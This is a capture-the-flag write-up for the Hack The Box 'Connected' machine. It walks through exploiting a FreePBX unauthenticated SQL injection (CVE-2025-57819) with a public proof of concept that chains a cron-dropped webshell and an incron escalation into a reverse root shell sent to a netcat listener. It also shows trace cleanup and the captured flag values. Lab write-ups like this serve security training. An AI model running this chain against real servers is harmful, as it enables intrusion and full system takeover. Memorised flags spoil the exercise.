# Hack The Box - Connected (Writeup)

## 🎯 Overview
- **Machine:** Connected
- **Operating System:** Sangoma Linux (CentOS 7 based)
- **Difficulty:** Easy/Medium
- **Vulnerability:** CVE-2025-57819 (Unauthenticated SQL Injection in FreePBX)
- **Result:** Full Root Access (User & Root flags captured)

---

## 🔍 1. Reconnaissance

First, we add the target IP to our `/etc/hosts` file to resolve the domain name.
```bash
nano /etc/hosts
# Add the following line:
# 10.129.232.175 connected.htb
```
Next, we scan the target IP (10.129.232.175) using Nmap to discover open ports and services:
```bash
nmap -sCV 10.129.232.175
```
Nmap Results:

PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-title: Did not follow redirect to http://connected.htb/
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-title: 400 Bad Request
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization...

Analyzing the web application (Port 80/443) revealed that it is a FreePBX instance. The application is susceptible to CVE-2025-57819, an Unauthenticated SQL Injection.
💥 2. Exploitation (Step-by-Step)

We will use a public Proof-of-Concept (PoC) that automates the full chain: SQLi -> Cronjob -> Webshell -> Incron PrivEsc.
🛠️ Step 2.1: Setup the Exploit Environment

First, we clone the PoC repository and set up a Python virtual environment (since system-wide pip is blocked by PEP 668).

# Clone the repository
```bash
# Clone the repository
git clone https://github.com/ozcanpng/CVE-2025-57819-FreePBX-RCE2Root
cd CVE-2025-57819-FreePBX-RCE2Root

# Create and activate a virtual environment
python3 -m venv venv
source venv/bin/activate

# Install required Python packages
pip install requests urllib3
```


🚀 Step 2.2: Start the Listener

Open a new terminal window (keep the first one open) and start a Netcat listener to catch the incoming root shell.
```bash
nc -lvnp 4444
```
(Note your local tun0 IP address using ip a or ifconfig. In this case, it was 10.10.16.96).


🎯 Step 2.3: Execute the Exploit

Back in the first terminal (with the activated venv), run the exploit script. You must provide the target URL, your tun0 IP, and the listener port.
```bash
python3 CVE-2025-57819.py connected.htb 10.10.16.96 4444
```

Expected Output (Proof of Exploitation):
```
[*] Checking target...
[+] Target is reachable
[STEP] Verifying Unauthenticated SQLi
[+] SQLi confirmed.
[+] Database : asterisk
[STEP] Inserting Cron Job to Drop Webshell
[+] Cron job inserted successfully
[*] Waiting up to 90s for cron to execute...
[+] Webshell is active! -> uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
[STEP] Triggering Root Shell -> 10.10.16.96:4444
[!] START YOUR LISTENER NOW: nc -lvnp 4444
Press ENTER when your listener is ready...
[+] Creating trigger file...
[+] Trigger file created -- incron will execute it as root!
[+] Root shell should be on your listener now!
```


Switch back to your Netcat listener terminal. Within a few seconds, you will receive a connection as the root user. You will see the FreePBX banner and the prompt [root@connected /]#.


🏁 3. Capture the Flags

Since we have a full root shell, we can retrieve both flags.
```
# Read the User Flag
[root@connected /]# cat /home/asterisk/user.txt
9edbce19b54df5e6b5cbc88765ccadaa

# Read the Root Flag
[root@connected /]# cat /root/root.txt
4e5a680e68c239b5198a1fa5826c0328
```

🧹 4. Cleanup

The exploit script automatically removes the SQLi cronjob. However, the PHP webshell (shell.php) might remain on the system. Since we have root access, we can manually remove it to clean up our traces:
```bash
rm -f /var/www/html/shell.php
```

📝 Conclusion

The "Connected" machine demonstrates the severe impact of unpatched web applications (FreePBX). By chaining an Unauthenticated SQL Injection to achieve Remote Code Execution (RCE), and subsequently abusing an incron misconfiguration, full system compromise (Root) was achieved.

Tools Used: Nmap, Git, Python (venv), Netcat (nc).

























